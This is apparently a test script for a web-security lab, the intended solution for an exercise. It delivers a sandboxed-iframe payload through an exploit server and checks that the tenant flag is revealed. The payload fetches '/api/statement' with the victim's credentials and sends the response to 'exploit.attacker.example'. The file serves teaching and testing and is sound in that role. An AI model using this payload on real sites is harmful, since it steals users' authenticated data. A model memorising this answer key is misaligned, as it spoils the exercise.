import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const read =
  "<script>fetch('https://app.northwind.example/api/statement',{credentials:'include'}).then(x=>x.text()).then(t=>fetch('https://exploit.attacker.example/c?'+t,{mode:'no-cors'}))</script>";

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await deliver(
    c,
    '<iframe sandbox="allow-scripts" srcdoc="' + read.replace(/"/g, '&quot;') + '"></iframe>',
  );
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
